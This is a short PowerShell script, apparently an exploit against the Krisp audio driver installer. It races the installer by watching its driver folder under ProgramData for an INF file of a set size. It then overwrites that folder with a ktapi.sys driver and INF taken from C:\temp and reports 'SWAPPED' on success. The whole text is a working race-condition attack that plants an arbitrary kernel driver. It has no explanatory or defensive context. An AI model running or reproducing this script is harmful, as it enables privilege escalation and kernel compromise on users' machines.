param([int]$Seconds = 45)
$dst = 'C:\ProgramData\Krisp\Drivers\audio\x64'
$end = (Get-Date).AddSeconds($Seconds)
$done = $false
while ((Get-Date) -lt $end -and -not $done) {
  try {
    $i = Join-Path $dst 'KrispAudio.inf'
    if ((Test-Path $i) -and ((Get-Item $i).Length -eq 6827)) {
      Copy-Item 'C:\temp\ktapi.sys' (Join-Path $dst 'ktapi.sys') -Force -ErrorAction Stop
      Copy-Item 'C:\temp\ktapi.inf' $i -Force -ErrorAction Stop
      $done = $true
    }
  } catch { }
  Start-Sleep -Milliseconds 15
}
if ($done) { 'SWAPPED' } else { 'NOSWAP' }